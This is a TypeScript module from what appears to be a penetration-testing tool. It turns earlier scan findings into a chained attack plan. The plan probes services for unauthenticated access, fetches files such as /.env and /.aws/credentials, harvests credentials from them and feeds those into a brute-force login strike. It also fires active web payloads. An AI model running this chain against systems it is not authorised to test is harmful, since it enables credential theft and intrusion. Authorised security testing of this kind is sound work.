// AI multi-planned attacking — the last stage of the pipeline.
// It reads every FAIL/WARN finding collected by the earlier stages (plus the
// imported findings in Attack mode), builds ONE prioritised multi-step strike
// plan, then executes it with the existing service / web / credential /
// disclosure primitives. Confirmed strikes are written back as FAIL findings
// ("exploitable now"); resisted strikes are INFO evidence the target held;
// static RE evidence becomes a manual-validation note. Chaining: secrets
// fetched by the disclosure strike are fed into the credential strike.

import { Report, type Sev } from "./report";
import * as brute from "./brute";
import * as httpx from "./http";
import * as netx from "./net";
import * as packets from "./packets";
import type { Creds } from "./brute";

export interface AiFinding {
  sev: Sev;
  section: string;
  title: string;
  detail: string;
}

export interface AiContext {
  host: string;
  ip: string;
  isIp: boolean;
  openPorts: number[];
  baseUrl: string | null;
  tlsPort: number | null;
  loginForm: { url: string; userField: string; passField: string } | null;
  creds: Creds[];
  maxLoginAttempts: number;
  subs: string[];
  /** Credentials extracted by the disclosure strike (chaining). */
  extraCreds: Creds[];
}

type Outcome = "confirmed" | "partial" | "resisted" | "note";

interface AiResult {
  outcome: Outcome;
  detail: string;
}

interface AiStep {
  id: string;
  label: string;
  phase: number;
  sourceSev: Sev;
  sourceTitle: string;
  run: (ctx: AiContext) => Promise<AiResult>;
}

const SEC = "AI multi-attack";
const UA = "LabScope-AI/1.0";

function portFrom(text: string, def: number): number {
  const m = text.match(/:(\d{2,5})\b/) || text.match(/port\s*(\d{2,5})/i);
  if (m) {
    const p = parseInt(m[1], 10);
    if (p >= 1 && p <= 65535) return p;
  }
  return def;
}

function sevRank(s: Sev): number {
  return s === "FAIL" ? 0 : s === "WARN" ? 1 : 2;
}

function svcResult(found: boolean, detail: string, resisted: string): AiResult {
  return found
    ? { outcome: "confirmed", detail }
    : { outcome: "resisted", detail: resisted + (detail ? ` — ${detail}` : "") };
}

type ServiceCheck = (ctx: AiContext, port: number) => Promise<{ found: boolean; detail: string }>;

const SERVICE_RULES: { id: string; label: string; re: RegExp; defPort: number; check: ServiceCheck; resisted: string }[] = [
  { id: "redis", label: "Redis unauthenticated strike", re: /redis/i, defPort: 6379, check: (c, p) => brute.checkRedisNoAuth(c.ip, p), resisted: "Redis refused unauthenticated commands" },
  { id: "elastic", label: "Elasticsearch unauthenticated strike", re: /elasticsearch/i, defPort: 9200, check: (c, p) => brute.checkElasticNoAuth(c.ip, p), resisted: "Elasticsearch refused unauthenticated access" },
  { id: "ftp", label: "FTP anonymous-login strike", re: /\bftp\b|file transfer protocol/i, defPort: 21, check: (c, p) => brute.checkFtpAnonymous(c.ip, p), resisted: "FTP anonymous login refused" },
  { id: "smtp", label: "SMTP open-relay strike", re: /\bsmtp\b|open relay/i, defPort: 25, check: (c, p) => brute.checkSmtpOpenRelay(c.ip, p), resisted: "SMTP relay refused the test message" },
  { id: "memcached", label: "Memcached unauthenticated strike", re: /memcached/i, defPort: 11211, check: (c, p) => brute.checkMemcached(c.ip, p), resisted: "Memcached refused unauthenticated stats" },
  { id: "docker", label: "Docker API strike", re: /docker/i, defPort: 2375, check: (c, p) => brute.checkDockerApi(c.ip, p), resisted: "Docker API refused unauthenticated access" },
];

const WEB_RE = /sql injection|\bsqli\b|\bxss\b|cross-site|reflected|traversal|\blfi\b|\brfi\b|ssrf|open redirect|command injection|remote code|template injection|\bssti\b|\bxxe\b|file inclusion|\binjection\b|unrestricted file|\bupload\b/i;
const DISC_RE = /\.env|backup|exposed|disclos|\.git\b|phpinfo|actuator|swagger|wp-config|directory listing|index of|source\s?map|\.sql\b|sql dump|debug endpoint/i;
const LOGIN_RE = /login|sign[-\s]?in|credential|default password|weak password|default cred|\bauth\b/i;
const TLS_RE = /tls|ssl|certificate|\bhsts\b|cipher|protocol version|weak crypto/i;
const TAKEOVER_RE = /subdomain takeover|dangling|takeover/i;
const RE_RE = /hardcoded|\baws\b|secret|private key|capability|dangerous permission|send_sms|process execution|dynamic code|reverse engineering|malicious|backdoor|trojan|\bminer\b|ransom/i;

export const DISC_PATHS = ["/.env", "/.git/config", "/wp-config.php.bak", "/backup.sql", "/db.sql", "/debug", "/phpinfo.php", "/actuator/env", "/swagger-ui.html", "/.aws/credentials"];

export function classifyDisclosure(path: string, body: string): string | null {
  const b = body.slice(0, 100000);
  if (/^\s*[A-Za-z][\w.-]*\s*=/m.test(b) && /(secret|pass|pwd|api[_-]?key|token|aws_|dsn|db_|database_url)/i.test(b)) return "readable secrets/config file";
  if (/\[remote\s|ref:\s*refs\//i.test(b)) return "git configuration exposed";
  if (/create table|insert into/i.test(b)) return "SQL dump readable";
  if (/propertySources/i.test(b)) return "Spring actuator env exposed";
  if (/index of \//i.test(b) && (path === "/" || path.endsWith("/"))) return "directory listing readable";
  if (/(password|secret|api[_-]?key|private key|aws_access|begin (rsa|openssh|ec) private key)/i.test(b) && b.length > 80) return "sensitive content readable";
  return null;
}

export function extractCreds(body: string): Creds[] {
  const users: string[] = [];
  const passes: string[] = [];
  for (const line of body.slice(0, 20000).split(/\r?\n/)) {
    const m = line.match(/^\s*([A-Za-z][\w.-]*)\s*[:=]\s*"?([^"\s]{1,64})"?/);
    if (!m) continue;
    const key = m[1].toLowerCase();
    const val = m[2].trim();
    if (!val) continue;
    if (/(user|login|email|account)/.test(key) && users.length < 5) users.push(val);
    else if (/(pass|pwd|secret|token|key)/.test(key) && passes.length < 5) passes.push(val);
  }
  const out: Creds[] = [];
  for (const u of users) for (const p of passes) {
    if (out.length >= 10) return out;
    out.push({ user: u, pass: p });
  }
  return out;
}

async function disclosureStrike(ctx: AiContext, extraPaths: string[]): Promise<AiResult> {
  if (!ctx.baseUrl) return { outcome: "resisted", detail: "no HTTP base URL for disclosure fetches" };
  const base = ctx.baseUrl.replace(/\/+$/, "");
  const paths: string[] = [];
  for (const p of [...extraPaths, ...DISC_PATHS]) {
    if (p && !paths.includes(p) && paths.length < 12) paths.push(p);
  }
  const hits: string[] = [];
  let answered200 = 0;
  for (const p of paths) {
    try {
      const res = await netx.proxyFetch(base + p, { headers: { "user-agent": UA }, redirect: "manual" });
      if (res.status !== 200) continue;
      answered200++;
      const body = (await res.text().catch(() => "")).slice(0, 100000);
      const what = classifyDisclosure(p, body);
      if (what) {
        hits.push(`${p} (${what})`);
        for (const c of extractCreds(body)) {
          if (!ctx.extraCreds.some((e) => e.user === c.user && e.pass === c.pass)) ctx.extraCreds.push(c);
        }
      }
    } catch { /* path unreachable — keep striking the rest */ }
  }
  if (hits.length) {
    const chain = ctx.extraCreds.length ? ` — extracted ${ctx.extraCreds.length} credential pair(s), fed into the credential strike` : "";
    return { outcome: "confirmed", detail: `readable: ${hits.join("; ")}${chain}` };
  }
  if (answered200) return { outcome: "partial", detail: `${answered200} sensitive-looking path(s) answered 200 but held no sensitive markers (empty/benign)` };
  return { outcome: "resisted", detail: "no sensitive files readable at the probed paths" };
}

async function webStrike(baseUrl: string): Promise<AiResult> {
  const tmp = new Report();
  await httpx.activeWebProbes(tmp, baseUrl);
  const c = tmp.counts();
  const titles = tmp.findings.filter((f) => f.sev === "FAIL" || f.sev === "WARN").slice(0, 3).map((f) => f.title);
  if (c.FAIL) return { outcome: "confirmed", detail: `active web payloads landed — ${titles.join("; ")}` };
  if (c.WARN) return { outcome: "partial", detail: `web payloads partially landed — ${titles.join("; ")}` };
  return { outcome: "resisted", detail: "active web payloads (SQLi/XSS/LFI/SSRF/redirect probes) were all blocked" };
}

function loginStrike(source: AiFinding): AiStep {
  return {
    id: "login", label: "Credential strike", phase: 4, sourceSev: source.sev, sourceTitle: source.title,
    run: async (ctx) => {
      const url = ctx.loginForm?.url ?? (ctx.baseUrl ? `${ctx.baseUrl.replace(/\/+$/, "")}/login` : null);
      if (!url) return { outcome: "note", detail: "no login endpoint known (no form discovered, no HTTP base URL)" };
      const seen = new Set<string>();
      const pairs: Creds[] = [];
      for (const c of [...ctx.extraCreds, ...ctx.creds]) {
        const k = `${c.user}\n${c.pass}`;
        if (!seen.has(k)) { seen.add(k); pairs.push(c); }
      }
      const res = await brute.bruteLogin(url, pairs, {
        maxAttempts: ctx.maxLoginAttempts, delayMs: 200,
        userField: ctx.loginForm?.userField ?? "username",
        passField: ctx.loginForm?.passField ?? "password",
      });
      const chained = ctx.extraCreds.some((c) => res.found !== null && c.user === res.found.user && c.pass === res.found.pass);
      if (res.found) return { outcome: "confirmed", detail: `${chained ? "chained from disclosed secrets — " : ""}credentials accepted: ${res.found.user}:${res.found.pass} at ${url} (tried ${res.tried})` };
      return { outcome: "resisted", detail: `no working credentials at ${url} (tried ${res.tried})` };
    },
  };
}

/** Build the prioritised multi-step strike plan from all findings. */
export function buildAiPlan(findings: AiFinding[], ctx: AiContext): AiStep[] {
  const actionable = findings
    .filter((f) => f.sev === "FAIL" || f.sev === "WARN")
    .slice()
    .sort((a, b) => sevRank(a.sev) - sevRank(b.sev));
  const added = new Map<string, AiStep>();
  const add = (s: AiStep) => { if (!added.has(s.id)) added.set(s.id, s); };

  for (const f of actionable) {
    const text = `${f.title} ${f.detail}`;
    for (const rule of SERVICE_RULES) {
      if (rule.re.test(text)) {
        add({
          id: rule.id, label: rule.label, phase: 1, sourceSev: f.sev, sourceTitle: f.title,
          run: async (c) => {
            const port = portFrom(text, rule.defPort);
            const res = await rule.check(c, port);
            return svcResult(res.found, res.detail, rule.resisted);
          },
        });
      }
    }
    if (/snmp/i.test(text)) {
      add({
        id: "snmp", label: "SNMP community strike", phase: 1, sourceSev: f.sev, sourceTitle: f.title,
        run: async (c) => {
          const sn = await packets.snmpProbe(c.ip);
          return sn.found
            ? { outcome: "partial", detail: `community 'public' accepted — ${sn.detail}` }
            : { outcome: "resisted", detail: `SNMP 'public' refused — ${sn.detail}` };
        },
      });
    }
    if (/zone transfer|\baxfr\b/i.test(text) && !ctx.isIp) {
      add({
        id: "axfr", label: "DNS zone-transfer strike", phase: 1, sourceSev: f.sev, sourceTitle: f.title,
        run: async (c) => {
          const ax = await brute.checkZoneTransfer(c.host);
          return svcResult(ax.found, ax.detail, "zone transfer refused");
        },
      });
    }
    if (DISC_RE.test(text)) {
      const extra = (text.match(/\/[A-Za-z0-9._~%/-]+/g) ?? []).filter((p) => p.length > 2 && p.length < 80);
      add({
        id: "disclosure", label: "Sensitive-file disclosure strike", phase: 2, sourceSev: f.sev, sourceTitle: f.title,
        run: (c) => disclosureStrike(c, extra),
      });
    }
    if (WEB_RE.test(text)) {
      add({
        id: "web", label: "Active web payload strike", phase: 3, sourceSev: f.sev, sourceTitle: f.title,
        run: async (c) => (c.baseUrl ? webStrike(c.baseUrl) : { outcome: "resisted" as Outcome, detail: "no HTTP base URL to strike" }),
      });
      for (const sub of ctx.subs.slice(0, 2)) {
        const scheme = ctx.baseUrl && ctx.baseUrl.startsWith("https") ? "https" : "http";
        add({
          id: `web-${sub}`, label: `Active web payloads on ${sub}`, phase: 3, sourceSev: f.sev, sourceTitle: f.title,
          run: () => webStrike(`${scheme}://${sub}`),
        });
      }
    }
    if (LOGIN_RE.test(text)) add(loginStrike(f));
    if (TLS_RE.test(text) && ctx.tlsPort) {
      const tlsPort = ctx.tlsPort;
      add({
        id: "tls", label: "TLS exploitability verification", phase: 5, sourceSev: f.sev, sourceTitle: f.title,
        run: async (c) => {
          const tmp = new Report();
          await httpx.tlsAudit(tmp, c.host, tlsPort);
          const tc = tmp.counts();
          const titles = tmp.findings.filter((x) => x.sev === "FAIL" || x.sev === "WARN").slice(0, 2).map((x) => x.title);
          if (tc.FAIL) return { outcome: "confirmed", detail: `TLS weakness verified exploitable — ${titles.join("; ")}` };
          if (tc.WARN) return { outcome: "partial", detail: `TLS hardening gaps confirmed (not directly weaponisable) — ${titles.join("; ")}` };
          return { outcome: "resisted", detail: "TLS re-audit found nothing weaponisable beyond the original warning" };
        },
      });
    }
    if (TAKEOVER_RE.test(text) && !ctx.isIp) {
      add({
        id: "takeover", label: "Dangling-DNS takeover check", phase: 5, sourceSev: f.sev, sourceTitle: f.title,
        run: async (c) => {
          try {
            const info = await netx.resolveAll(c.host);
            if (!info.cname.length) return { outcome: "note" as Outcome, detail: "host has no CNAME — takeover surface not present" };
            for (const t of info.cname) {
              const target = await netx.resolveAll(t.replace(/\.$/, ""));
              if (!target.a.length && !target.aaaa.length) {
                return { outcome: "confirmed" as Outcome, detail: `CNAME ${c.host} -> ${t} does not resolve — likely dangling and takeoverable` };
              }
            }
            return { outcome: "resisted" as Outcome, detail: `CNAME target(s) resolve (${info.cname.join(", ")}) — not dangling` };
          } catch (e) {
            return { outcome: "resisted" as Outcome, detail: `takeover check errored: ${String((e as Error)?.message ?? e).slice(0, 120)}` };
          }
        },
      });
    }
    if (RE_RE.test(text)) {
      add({
        id: "re", label: "RE evidence — manual validation", phase: 6, sourceSev: f.sev, sourceTitle: f.title,
        run: async () => ({
          outcome: "note" as Outcome,
          detail: "static RE evidence (secrets/capabilities in artifacts) — exploitation needs manual lab validation of the flagged sample; the AI does not fire artifact credentials automatically",
        }),
      });
    }
  }

  // Chaining fallbacks: a discovered login form, or disclosed files that may
  // leak credentials, both earn a credential strike even without a login finding.
  if (!added.has("login") && ctx.loginForm) {
    add(loginStrike({ sev: "WARN", section: "", title: "Login form discovered during scan", detail: ctx.loginForm.url }));
  } else if (!added.has("login") && added.has("disclosure") && ctx.baseUrl) {
    add(loginStrike({ sev: "WARN", section: "", title: "Chained credential strike (disclosed files may leak logins)", detail: "" }));
  }

  return [...added.values()].sort((a, b) => a.phase - b.phase || sevRank(a.sourceSev) - sevRank(b.sourceSev));
}

/** Execute the plan, writing strike outcomes back into the report. */
export async function runAiAttack(
  r: Report,
  findings: AiFinding[],
  ctx: AiContext,
  opts: { maxSteps: number; step?: (msg: string) => void; section?: string },
): Promise<void> {
  const sec = opts.section || SEC;
  const failN = findings.filter((f) => f.sev === "FAIL").length;
  const warnN = findings.filter((f) => f.sev === "WARN").length;
  const plan = buildAiPlan(findings, ctx);
  if (!plan.length) {
    r.info(sec, "No automated strikes planned", `${failN} fail · ${warnN} warn reviewed — no finding maps to an executable strike; fix FAILs first (manual review)`);
    return;
  }
  r.info(sec, "Multi-attack plan built", `${plan.length} strike(s) from ${failN} fail / ${warnN} warn findings — phases: service strikes → disclosure → web payloads → credentials → TLS/DNS → manual notes`);
  const exec = plan.slice(0, Math.max(1, opts.maxSteps));
  let confirmed = 0, partial = 0, resisted = 0, notes = 0;
  for (let i = 0; i < exec.length; i++) {
    const s = exec[i];
    opts.step?.(`AI strike ${i + 1}/${exec.length}: ${s.label}`);
    let res: AiResult;
    try {
      res = await s.run(ctx);
    } catch (e) {
      res = { outcome: "resisted", detail: `strike errored: ${String((e as Error)?.message ?? e).slice(0, 140)}` };
    }
    if (res.outcome === "confirmed") confirmed++;
    else if (res.outcome === "partial") partial++;
    else if (res.outcome === "resisted") resisted++;
    else notes++;
    const title = `Strike ${i + 1} — ${s.label}: ${res.outcome}`;
    const detail = `${res.detail} · source ${s.sourceSev}: ${s.sourceTitle}`;
    if (res.outcome === "confirmed") r.fail(sec, title, detail);
    else if (res.outcome === "partial") r.warn(sec, title, detail);
    else r.info(sec, title, detail);
  }
  if (plan.length > exec.length) {
    r.info(sec, `${plan.length - exec.length} strike(s) deferred by effort cap`, "raise the effort bar to run the full multi-attack plan");
  }
  r.info(sec, "AI multi-attack summary", `confirmed ${confirmed} · partial ${partial} · resisted ${resisted} · manual notes ${notes} — confirmed = penetrable now — strike these first`);
}
